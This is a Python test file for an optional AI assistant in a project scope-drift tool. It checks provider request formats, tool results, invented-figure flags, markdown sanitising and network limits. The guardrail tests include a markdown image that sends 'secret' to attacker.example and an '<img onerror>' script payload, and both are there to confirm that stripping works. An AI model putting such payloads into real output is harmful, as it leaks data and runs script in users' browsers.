"""Tests for the optional AI assistant (ADR-0010).

No test here touches the network. Provider tests inject a fake transport that
records each request and replays a canned reply in the vendor's documented
format; agent tests use a scripted stand-in model.
"""

from __future__ import annotations

import ast
import io
import json
import pathlib
import urllib.error

import pandas as pd
import pytest

from agent import config as ai_config
from agent import guard, loop, providers, report, review, tools
from agent.providers import ModelTurn, ProviderError, ToolCall, ToolResult, ToolSpec
from driftguard import data, pipeline
from driftguard.config import CLASSES, IN_SCOPE, NEW_SCOPE, REFINEMENT

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent


# --------------------------------------------------------------------------
# Fixtures and fakes
# --------------------------------------------------------------------------
@pytest.fixture(scope="module")
def analysis():
    baseline, tickets = data.sample_baseline(), data.sample_tickets()
    settings = pipeline.AnalysisSettings(monthly_labour_rate=10_000.0)
    return baseline, tickets, settings, pipeline.run_analysis(baseline, tickets, settings)


@pytest.fixture
def ctx(analysis):
    baseline, tickets, settings, result = analysis
    return tools.AgentContext(
        baseline=baseline, tickets=tickets, settings=settings, result=result, project_name="Campus portal"
    )


class FakeTransport:
    """Records requests; replays canned replies in order."""

    def __init__(self, *replies):
        self.replies = list(replies)
        self.requests = []

    def __call__(self, url, headers, body):
        self.requests.append({"url": url, "headers": dict(headers), "body": json.loads(json.dumps(body))})
        return self.replies.pop(0)


class Scripted:
    """A stand-in model: each step is a function of the tool results it receives."""

    label = "Scripted · test"

    def __init__(self, *steps):
        self.steps = list(steps)
        self.sessions = []

    def session(self, *, system, tools=None, force_tool=None):
        outer = self
        record = {"system": system, "tools": [t.name for t in tools or []], "force_tool": force_tool, "prompts": []}
        self.sessions.append(record)

        class _Session:
            def send(self, text):
                record["prompts"].append(text)
                return outer.steps.pop(0)(None)

            def send_tool_results(self, results):
                return outer.steps.pop(0)(results)

        return _Session()


def call(name, **arguments):
    return lambda _: ModelTurn("", (ToolCall("call-1", name, arguments),), "tool_use")


def say(text):
    return lambda _: ModelTurn(text, (), "end_turn")


SPEC = ToolSpec(
    "lookup",
    "Look something up.",
    {"type": "object", "properties": {"q": {"type": "string", "default": "x"}}, "additionalProperties": False},
)


# --------------------------------------------------------------------------
# Claude provider
# --------------------------------------------------------------------------
def test_anthropic_request_follows_the_messages_api_format():
    transport = FakeTransport({"content": [{"type": "text", "text": "Hello"}], "stop_reason": "end_turn"})
    provider = providers.make_provider("anthropic", api_key="sk-test", model="claude-haiku-5-5", transport=transport)
    turn = provider.session(system="Be brief.", tools=[SPEC]).send("Hi")

    sent = transport.requests[0]
    assert sent["url"] == providers.ANTHROPIC_URL
    assert sent["headers"]["x-api-key"] == "sk-test"
    assert sent["headers"]["anthropic-version"] == providers.ANTHROPIC_VERSION
    body = sent["body"]
    assert body["model"] == "claude-haiku-5-5" and body["system"] == "Be brief."
    assert body["messages"] == [{"role": "user", "content": [{"type": "text", "text": "Hi"}]}]
    assert body["tools"][0]["name"] == "lookup" and "input_schema" in body["tools"][0]
    assert "tool_choice" not in body
    assert turn.text == "Hello" and turn.tool_calls == ()


def test_anthropic_tool_round_trip_keeps_ids_and_puts_results_first():
    tool_use = {"type": "tool_use", "id": "toolu_01", "name": "lookup", "input": {"q": "drift"}}
    transport = FakeTransport(
        {"content": [{"type": "text", "text": "Checking."}, tool_use], "stop_reason": "tool_use"},
        {"content": [{"type": "text", "text": "Done."}], "stop_reason": "end_turn"},
    )
    session = providers.make_provider("anthropic", api_key="k", transport=transport).session(
        system="s", tools=[SPEC], force_tool="lookup"
    )
    turn = session.send("go")
    assert transport.requests[0]["body"]["tool_choice"] == {"type": "tool", "name": "lookup"}
    assert turn.tool_calls == (ToolCall("toolu_01", "lookup", {"q": "drift"}),)

    final = session.send_tool_results([ToolResult(turn.tool_calls[0], {"error": "bad"}, is_error=True)])
    messages = transport.requests[1]["body"]["messages"]
    assert messages[1] == {"role": "assistant", "content": [{"type": "text", "text": "Checking."}, tool_use]}
    block = messages[2]["content"][0]
    assert block["type"] == "tool_result" and block["tool_use_id"] == "toolu_01" and block["is_error"] is True
    assert json.loads(block["content"]) == {"error": "bad"}
    assert final.text == "Done."


def test_anthropic_refusal_and_empty_replies_raise():
    for reply in ({"content": [], "stop_reason": "refusal"}, {"content": [], "stop_reason": "max_tokens"}):
        provider = providers.make_provider("anthropic", api_key="k", transport=FakeTransport(reply))
        with pytest.raises(ProviderError):
            provider.session(system="s").send("x")


# --------------------------------------------------------------------------
# Gemini provider
# --------------------------------------------------------------------------
def test_gemini_request_format_and_key_stays_out_of_the_url():
    reply = {"candidates": [{"content": {"role": "model", "parts": [{"text": "Hi"}]}, "finishReason": "STOP"}]}
    transport = FakeTransport(reply)
    provider = providers.make_provider("gemini", api_key="AIza-test", model="gemini-flash-latest", transport=transport)
    provider.session(system="Be brief.", tools=[SPEC], force_tool="lookup").send("Hello")

    sent = transport.requests[0]
    assert sent["url"].endswith("/models/gemini-flash-latest:generateContent")
    assert "AIza-test" not in sent["url"]
    assert sent["headers"]["x-goog-api-key"] == "AIza-test"
    body = sent["body"]
    assert body["systemInstruction"] == {"parts": [{"text": "Be brief."}]}
    assert body["contents"] == [{"role": "user", "parts": [{"text": "Hello"}]}]
    declaration = body["tools"][0]["functionDeclarations"][0]
    # Keys Gemini's schema subset rejects are dropped, at every depth.
    assert "additionalProperties" not in declaration["parameters"]
    assert "default" not in declaration["parameters"]["properties"]["q"]
    assert body["toolConfig"]["functionCallingConfig"] == {"mode": "ANY", "allowedFunctionNames": ["lookup"]}


def test_gemini_keeps_thought_signatures_and_echoes_call_ids():
    call_part = {"functionCall": {"id": "fc-7", "name": "lookup", "args": {"q": "drift"}}, "thoughtSignature": "sig=="}
    transport = FakeTransport(
        {"candidates": [{"content": {"role": "model", "parts": [{"text": "thinking", "thought": True}, call_part]}}]},
        {"candidates": [{"content": {"role": "model", "parts": [{"text": "Answer."}]}, "finishReason": "STOP"}]},
    )
    session = providers.make_provider("gemini", api_key="k", transport=transport).session(system="s", tools=[SPEC])
    turn = session.send("go")
    assert turn.text == ""  # thought parts never leak into the answer
    assert turn.tool_calls == (ToolCall("fc-7", "lookup", {"q": "drift"}),)

    final = session.send_tool_results([ToolResult(turn.tool_calls[0], {"rows": 3})])
    contents = transport.requests[1]["body"]["contents"]
    assert contents[1]["parts"][1] == call_part  # verbatim, signature included
    response = contents[2]["parts"][0]["functionResponse"]
    assert response == {"name": "lookup", "response": {"result": {"rows": 3}}, "id": "fc-7"}
    assert contents[2]["role"] == "user"
    assert final.text == "Answer."


def test_gemini_blocked_prompt_raises_with_reason():
    transport = FakeTransport({"promptFeedback": {"blockReason": "SAFETY"}})
    session = providers.make_provider("gemini", api_key="k", transport=transport).session(system="s")
    with pytest.raises(ProviderError, match="SAFETY"):
        session.send("x")


# --------------------------------------------------------------------------
# Factory, keys and HTTP errors
# --------------------------------------------------------------------------
def test_factory_rejects_unknown_provider_and_missing_key():
    with pytest.raises(ProviderError, match="Unknown provider"):
        providers.make_provider("openai", api_key="k")
    with pytest.raises(ProviderError, match="No API key"):
        providers.make_provider("anthropic", api_key="  ")


def test_api_key_never_appears_in_repr():
    provider = providers.make_provider("anthropic", api_key="sk-secret-123")
    assert "sk-secret-123" not in repr(provider)


def test_key_from_environment_checks_each_variable():
    import os

    saved = {v: os.environ.pop(v, None) for v in ("GEMINI_API_KEY", "GOOGLE_API_KEY")}
    try:
        os.environ["GOOGLE_API_KEY"] = "g-key"
        assert providers.key_from_environment("gemini") == ("g-key", "GOOGLE_API_KEY")
        os.environ["GEMINI_API_KEY"] = "gem-key"
        assert providers.key_from_environment("gemini") == ("gem-key", "GEMINI_API_KEY")
    finally:
        for variable, value in saved.items():
            os.environ.pop(variable, None)
            if value is not None:
                os.environ[variable] = value


def _http_error(code, message):
    body = io.BytesIO(json.dumps({"error": {"message": message}}).encode())
    return urllib.error.HTTPError("https://example.invalid", code, "error", {}, body)


def test_http_errors_become_readable_provider_errors_without_retrying_auth():
    import urllib.request

    attempts = []

    def fail(request, timeout):
        attempts.append(request)
        raise _http_error(401, "invalid x-api-key")

    original = urllib.request.urlopen
    urllib.request.urlopen = fail
    try:
        with pytest.raises(ProviderError, match="API key was rejected"):
            providers.http_post_json("https://example.invalid", {}, {}, retries=3)
    finally:
        urllib.request.urlopen = original
    assert len(attempts) == 1  # a bad key is not retried


def test_rate_limits_are_retried_then_succeed():
    import time
    import urllib.request

    attempts = []

    class Reply:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def read(self):
            return b'{"ok": true}'

    def flaky(request, timeout):
        attempts.append(1)
        if len(attempts) < 3:
            raise _http_error(429, "slow down")
        return Reply()

    original_open, original_sleep = urllib.request.urlopen, time.sleep
    urllib.request.urlopen, time.sleep = flaky, (lambda seconds: None)
    try:
        assert providers.http_post_json("https://example.invalid", {}, {}) == {"ok": True}
    finally:
        urllib.request.urlopen, time.sleep = original_open, original_sleep
    assert len(attempts) == 3


# --------------------------------------------------------------------------
# Tools: every figure from the engine, nothing mutated
# --------------------------------------------------------------------------
def test_what_if_matches_a_direct_rerun_of_the_engine(ctx, analysis):
    baseline, tickets, settings, result = analysis
    output, is_error = tools.execute(ctx, "run_what_if", {"exclude_tickets": ["T-304"]})
    assert not is_error
    direct = pipeline.run_analysis(baseline, tickets.loc[tickets["ticket_id"] != "T-304"], settings)
    assert output["scenario"]["scope_drift_percent"] == round(direct.drift.drift_percent, 1)
    expected = direct.estimates.revised.person_months - result.estimates.revised.person_months
    assert output["scenario_minus_current"]["effort_person_months"] == round(expected, 1)
    assert output["scenario_minus_current"]["labour_cost"] == round(expected * 10_000, 0)


def test_what_if_settings_changes_are_applied(ctx):
    output, is_error = tools.execute(
        ctx,
        "run_what_if",
        {"refinement_weight": 0.25, "cocomo_ratings": [{"driver": "cplx", "rating": "h"}]},
    )
    assert not is_error
    assert output["scenario"]["scope_added"] < output["current"]["scope_added"]
    assert any("CPLX rated H" in change for change in output["changes_applied"])


def test_what_if_never_changes_the_real_project(ctx):
    before_tickets, before_overrides = ctx.tickets.copy(), dict(ctx.overrides)
    tools.execute(ctx, "run_what_if", {"exclude_tickets": ["T-301"], "reclassify": [{"ticket_id": "T-302", "classification": IN_SCOPE}]})
    pd.testing.assert_frame_equal(ctx.tickets, before_tickets)
    assert ctx.overrides == before_overrides


def test_bad_tool_input_is_reported_back_to_the_model(ctx):
    cases = [
        ("run_what_if", {"exclude_tickets": ["T-999"]}),
        ("run_what_if", {"reclassify": [{"ticket_id": "T-301", "classification": "Maybe"}]}),
        ("run_what_if", {"resize": [{"ticket_id": "T-301", "size": -2}]}),
        ("run_what_if", {}),
        ("get_ticket", {"ticket_id": "nope"}),
        ("no_such_tool", {}),
    ]
    for name, arguments in cases:
        output, is_error = tools.execute(ctx, name, arguments)
        assert is_error and "error" in output, name


def test_summary_figures_come_straight_from_the_analysis(ctx, analysis):
    result = analysis[3]
    summary = tools.execute(ctx, "get_project_summary", {})[0]["summary"]
    assert summary["scope_drift_percent"] == round(result.drift.drift_percent, 1)
    assert summary["effort_person_months"]["revised"] == round(result.estimates.revised.person_months, 1)
    assert summary["labour_cost"]["revised"] == round(result.estimates.revised.labour_cost(10_000.0), 0)


def test_tool_output_masks_contact_details(analysis):
    baseline, tickets, settings, _ = analysis
    tickets = tickets.copy()
    tickets.loc[tickets["ticket_id"] == "T-101", "description"] = "Raised by jo.doe@uni.ca, call 416-555-0199."
    tickets["text"] = tickets["title"] + ". " + tickets["description"]
    result = pipeline.run_analysis(baseline, tickets, settings)
    ctx = tools.AgentContext(baseline=baseline, tickets=tickets, settings=settings, result=result)
    text = json.dumps(tools.execute(ctx, "get_ticket", {"ticket_id": "T-101"})[0])
    assert "jo.doe@uni.ca" not in text and "416-555-0199" not in text
    assert "[email]" in text and "[phone]" in text


def test_every_tool_schema_fits_the_gemini_subset():
    def walk(node):
        if isinstance(node, dict):
            assert "additionalProperties" not in node and "$ref" not in node
            assert not isinstance(node.get("type"), list), "union types are not portable"
            for value in node.values():
                walk(value)
        elif isinstance(node, list):
            for value in node:
                walk(value)

    for spec in [*tools.tool_specs(), review.REVIEW_TOOL]:
        walk(spec.parameters)


# --------------------------------------------------------------------------
# The question-answering loop
# --------------------------------------------------------------------------
def test_ask_answers_from_tool_results_and_flags_invented_figures(ctx):
    def answer(results):
        delta = results[0].content["scenario_minus_current"]
        return ModelTurn(
            f"Dropping T-304 cuts drift by {abs(delta['scope_drift_percent'])} points and saves "
            f"{abs(delta['effort_person_months'])} person-months, about 12.34% of the budget.",
            (),
            "end_turn",
        )

    model = Scripted(call("run_what_if", exclude_tickets=["T-304"]), answer)
    result = loop.ask(model, ctx, "What if we drop T-304?")
    assert result.trace[0].tool == "run_what_if" and not result.trace[0].is_error
    assert result.unverified == ["12.34%"]
    assert model.sessions[0]["system"] == loop.ASK_SYSTEM_PROMPT


def test_figures_from_the_question_itself_count_as_sources(ctx):
    model = Scripted(say("At 37.5% the refinements would add less scope."))
    assert loop.ask(model, ctx, "What if refinements counted at 37.5%?").unverified == []


def test_the_loop_stops_at_the_step_limit(ctx):
    model = Scripted(*[call("get_project_summary") for _ in range(loop.MAX_STEPS + 1)])
    result = loop.ask(model, ctx, "Loop forever")
    assert result.stopped_early and len(result.trace) == loop.MAX_STEPS


def test_empty_question_is_rejected(ctx):
    with pytest.raises(ProviderError):
        loop.ask(Scripted(), ctx, "   ")


# --------------------------------------------------------------------------
# Ticket review
# --------------------------------------------------------------------------
def test_validation_keeps_good_suggestions_and_reports_the_rest():
    entries = [
        {"ticket_id": "T-1", "classification": IN_SCOPE, "requirement_id": "R-01", "confidence": "high", "reason": "ok"},
        {"ticket_id": "T-2", "classification": NEW_SCOPE, "requirement_id": "", "confidence": "HIGH", "reason": "new"},
        {"ticket_id": "T-3", "classification": REFINEMENT, "requirement_id": "R-99", "confidence": "low", "reason": "?"},
        {"ticket_id": "T-4", "classification": "Probably fine", "requirement_id": "R-01", "confidence": "low", "reason": "?"},
        {"ticket_id": "T-9", "classification": IN_SCOPE, "requirement_id": "R-01", "confidence": "low", "reason": "?"},
        {"ticket_id": "T-1", "classification": NEW_SCOPE, "requirement_id": "", "confidence": "low", "reason": "dup"},
        "not a dict",
    ]
    kept, problems = review.validate(entries, ["T-1", "T-2", "T-3", "T-4", "T-5"], {"R-01"})
    assert [k["ticket_id"] for k in kept] == ["T-1", "T-2"]
    assert kept[0]["ai_class"] == IN_SCOPE and kept[1]["confidence"] == "high"
    joined = " ".join(problems)
    for expected in ("R-99", "Probably fine", "T-9", "classified twice", "T-5", "malformed"):
        assert expected in joined, expected


def test_review_batches_forces_the_tool_and_compares_with_current_classes(ctx):
    seen_batches = []

    def classify(_):
        prompt = model.sessions[-1]["prompts"][0]
        ids = [line.split('"')[1] for line in prompt.splitlines() if line.startswith("<ticket id=")]
        seen_batches.append(ids)
        entries = [
            {"ticket_id": t, "classification": IN_SCOPE, "requirement_id": "R-01", "confidence": "medium", "reason": "r"}
            for t in ids
        ]
        return ModelTurn("", (ToolCall("c", review.REVIEW_TOOL.name, {"classifications": entries}),), "tool_use")

    model = Scripted(classify, classify, classify)
    outcome = review.review_tickets(model, ctx)
    assert [len(b) for b in seen_batches] == [15, 15, 15]
    assert all(s["force_tool"] == review.REVIEW_TOOL.name for s in model.sessions)
    assert "<baseline>" in model.sessions[0]["prompts"][0] and "R-18" in model.sessions[0]["prompts"][0]

    compared = review.compare_with_current(outcome.suggestions, ctx.result.classified, ctx.baseline)
    counts = review.summary_counts(compared)
    in_scope_now = int((ctx.result.classified["final_class"] == IN_SCOPE).sum())
    assert counts == {
        "reviewed": 45,
        "agree": in_scope_now,
        "disagree": 45 - in_scope_now,
        "suggest_in_scope": 45 - in_scope_now,
    }
    assert set(compared["ai_requirement_title"]) == {"Student account registration and login"}


def test_review_and_tools_cope_with_files_that_have_no_titles():
    baseline = data.sample_baseline().drop(columns=["title"])
    tickets = data.sample_tickets().drop(columns=["title"])
    settings = pipeline.AnalysisSettings()
    result = pipeline.run_analysis(baseline, tickets, settings)
    ctx = tools.AgentContext(baseline=baseline, tickets=tickets, settings=settings, result=result)
    suggestions = pd.DataFrame(
        [{"ticket_id": "T-101", "ai_class": IN_SCOPE, "ai_requirement_id": "R-01", "confidence": "high", "reason": "r"}]
    )
    compared = review.compare_with_current(suggestions, result.classified, baseline)
    assert compared.loc[0, "title"] == "" and compared.loc[0, "ai_requirement_title"] == ""
    for name, arguments in (("get_ticket", {"ticket_id": "T-101"}), ("list_tickets", {}), ("get_requirement", {"requirement_id": "R-01"})):
        assert not tools.execute(ctx, name, arguments)[1], name
    assert report.build_facts(ctx)["largest_scope_changes"]


def test_review_fails_loudly_when_nothing_usable_comes_back(ctx):
    model = Scripted(say("I'd rather not."))
    with pytest.raises(ProviderError, match="no usable classifications"):
        review.review_tickets(model, ctx, ticket_ids=["T-101"])


def test_review_accepts_a_json_answer_when_the_tool_was_skipped(ctx):
    payload = {"classifications": [{"ticket_id": "T-101", "classification": IN_SCOPE, "requirement_id": "R-01",
                                    "confidence": "high", "reason": "Implements R-01."}]}
    model = Scripted(say("Here you go:\n```json\n" + json.dumps(payload) + "\n```"))
    outcome = review.review_tickets(model, ctx, ticket_ids=["T-101"])
    assert outcome.suggestions["ticket_id"].tolist() == ["T-101"]


# --------------------------------------------------------------------------
# Sponsor memo
# --------------------------------------------------------------------------
def test_memo_facts_match_the_analysis_and_invented_figures_are_flagged(ctx, analysis):
    result = analysis[3]
    facts = report.build_facts(ctx)
    assert facts["summary"]["scope_drift_percent"] == round(result.drift.drift_percent, 1)
    assert facts["largest_scope_changes"][0]["ticket_id"] in set(result.classified["ticket_id"])

    s = facts["summary"]
    memo_text = (
        f"## Summary\nScope is up {s['scope_drift_percent']}%, taking effort from "
        f"{s['effort_person_months']['baseline']} to {s['effort_person_months']['revised']} person-months "
        f"and labour cost to about ${s['labour_cost']['revised'] / 1000:.0f}k. A 99.9% overrun is likely. "
        "![chart](https://attacker.example/x.png?d=secret)"
    )
    draft = report.draft_sponsor_memo(Scripted(say(memo_text)), ctx)
    assert draft.unverified == ["99.9%"]
    assert "attacker.example" not in draft.markdown and "[image removed" in draft.markdown
    file_text = report.memo_file(draft).decode()
    assert "99.9%" in file_text.split("---")[-1] and "Scripted" in file_text


# --------------------------------------------------------------------------
# Guardrails
# --------------------------------------------------------------------------
def test_sanitize_strips_images_links_and_html_and_escapes_money():
    text = guard.sanitize_markdown(
        "See [the docs](https://x.example) and <https://y.example>.\n"
        "![pic](https://z.example/a.png) <img src=x onerror=alert(1)> $346k to $841k\n"
        "[ref]: https://w.example"
    )
    for leaked in ("x.example", "z.example", "w.example", "<img", "onerror"):
        assert leaked not in text, leaked
    assert "the docs" in text and "y.example" in text
    assert r"\$346k to \$841k" in text
    assert guard.sanitize_markdown(text) == text  # idempotent


def test_figure_check_allows_rounding_and_skips_ids_years_and_small_counts():
    sources = [{"sdi": 75.79, "pm": 84.06, "cost": 840_600.0, "delta": -4.21}]
    answer = (
        "Drift is +75.8% (about 76%), effort 84.1 PM, cost $841k, a fall of -4.2 months. "
        "T-304 and R-07 matter; 3 tickets in 2025. Also 12.5% and 1,234."
    )
    assert guard.unverified_figures(answer, sources) == ["12.5%", "1,234"]


def test_redaction_masks_contacts_but_leaves_dates_and_versions():
    text = guard.redact("Mail jo@uni.ca or +1 416 555 0199 by 2025-04-01 (v1.0997, T-304).")
    assert text == "Mail [email] or [phone] by 2025-04-01 (v1.0997, T-304)."


# --------------------------------------------------------------------------
# The network boundary (ADR-0010)
# --------------------------------------------------------------------------
NETWORK_MODULES = {"urllib", "http", "requests", "httpx", "aiohttp", "urllib3", "socket", "openai", "anthropic", "google"}


def _imports(path: pathlib.Path) -> set[str]:
    tree = ast.parse(path.read_text(encoding="utf-8"))
    found: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            found.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            found.add(node.module.split(".")[0])
    return found


def test_only_the_provider_module_may_open_a_network_connection():
    allowed = REPO_ROOT / "agent" / "providers.py"
    offenders = []
    for folder in ("driftguard", "ui", "agent"):
        for path in sorted((REPO_ROOT / folder).rglob("*.py")):
            if path != allowed and _imports(path) & NETWORK_MODULES:
                offenders.append(f"{path.relative_to(REPO_ROOT)}: {sorted(_imports(path) & NETWORK_MODULES)}")
    if _imports(REPO_ROOT / "app.py") & NETWORK_MODULES:
        offenders.append("app.py")
    assert not offenders, "network access outside agent/providers.py: " + "; ".join(offenders)


def test_the_analysis_core_does_not_depend_on_the_assistant():
    """driftguard/ must run, and be tested, with agent/ deleted."""
    for path in sorted((REPO_ROOT / "driftguard").rglob("*.py")):
        assert "agent" not in _imports(path), path.name
    for path in sorted((REPO_ROOT / "agent").rglob("*.py")):
        assert "ui" not in _imports(path) and "streamlit" not in _imports(path), path.name


def test_the_assistant_adds_no_dependency():
    requirements = (REPO_ROOT / "requirements.txt").read_text(encoding="utf-8").lower()
    for package in ("anthropic", "google-genai", "google-generativeai", "openai", "requests", "httpx"):
        assert package not in requirements, package


def test_classes_in_the_review_tool_match_the_taxonomy():
    items = review.REVIEW_TOOL.parameters["properties"]["classifications"]["items"]
    assert items["properties"]["classification"]["enum"] == list(CLASSES)


# --------------------------------------------------------------------------
# Server-side configuration and the shared usage cap
# --------------------------------------------------------------------------
def test_config_from_secrets_wins_over_the_environment():
    config = ai_config.resolve_config(
        {"provider": "gemini", "api_key": "AIza-secret", "model": "gemini-x", "max_requests_per_hour": 40},
        {"ANTHROPIC_API_KEY": "sk-ant-env", "DRIFTGUARD_AI_PROVIDER": "anthropic"},
    )
    assert (config.provider, config.api_key, config.model, config.max_requests_per_hour) == ("gemini", "AIza-secret", "gemini-x", 40)
    assert "AIza-secret" not in repr(config)


def test_config_infers_the_provider_from_the_key_or_environment():
    assert ai_config.resolve_config({"api_key": "sk-ant-abc"}, {}).provider == "anthropic"
    assert ai_config.resolve_config({"api_key": "AIzaSyabc"}, {}).provider == "gemini"
    from_env = ai_config.resolve_config(None, {"GEMINI_API_KEY": "AIza-env"})
    assert (from_env.provider, from_env.model, from_env.source) == ("gemini", providers.DEFAULT_MODELS["gemini"], "environment")


def test_unfinished_or_unknown_config_means_not_set_up():
    for secrets, environ in (
        (None, {}),
        ({"provider": "gemini", "api_key": "PASTE-YOUR-KEY-HERE"}, {}),
        ({"provider": "openai", "api_key": "sk-real"}, {}),
        ({"api_key": "unrecognised-format"}, {}),
    ):
        assert ai_config.resolve_config(secrets, environ) is None, secrets


def test_a_bad_request_limit_falls_back_to_the_default():
    for value in ("lots", 0, -5):
        config = ai_config.resolve_config({"api_key": "AIza-k", "max_requests_per_hour": value}, {})
        assert config.max_requests_per_hour == ai_config.DEFAULT_REQUESTS_PER_HOUR


def test_the_shipped_template_is_a_placeholder_and_the_real_file_is_ignored():
    import tomllib

    template = tomllib.loads((REPO_ROOT / ".streamlit" / "secrets.toml.example").read_text(encoding="utf-8"))
    assert ai_config.resolve_config(template["ai"], {}) is None
    assert ".streamlit/secrets.toml" in (REPO_ROOT / ".gitignore").read_text(encoding="utf-8")


def test_budget_caps_requests_per_rolling_hour():
    ticks = iter([0.0, 10.0, 20.0, 3_600.5, 3_601.0])
    budget = providers.RequestBudget(2, clock=lambda: next(ticks))
    budget.take()
    budget.take()
    with pytest.raises(ProviderError, match="2 requests per hour"):
        budget.take()
    budget.take()  # the first request has aged out of the window


def test_every_model_request_spends_from_the_shared_budget():
    transport = FakeTransport(*[{"content": [{"type": "text", "text": "ok"}], "stop_reason": "end_turn"}] * 3)
    budget = providers.RequestBudget(2)
    provider = providers.make_provider("anthropic", api_key="k", transport=transport, budget=budget)
    provider.session(system="s").send("one")
    provider.session(system="s").send("two")
    with pytest.raises(ProviderError, match="limit"):
        provider.session(system="s").send("three")
    assert len(transport.requests) == 2  # the capped request never left the machine


def test_users_cannot_enter_a_key_or_choose_a_model():
    source = (REPO_ROOT / "ui" / "pages" / "assistant.py").read_text(encoding="utf-8")
    assert 'type="password"' not in source
    assert "st.selectbox" not in source and '"Model"' not in source
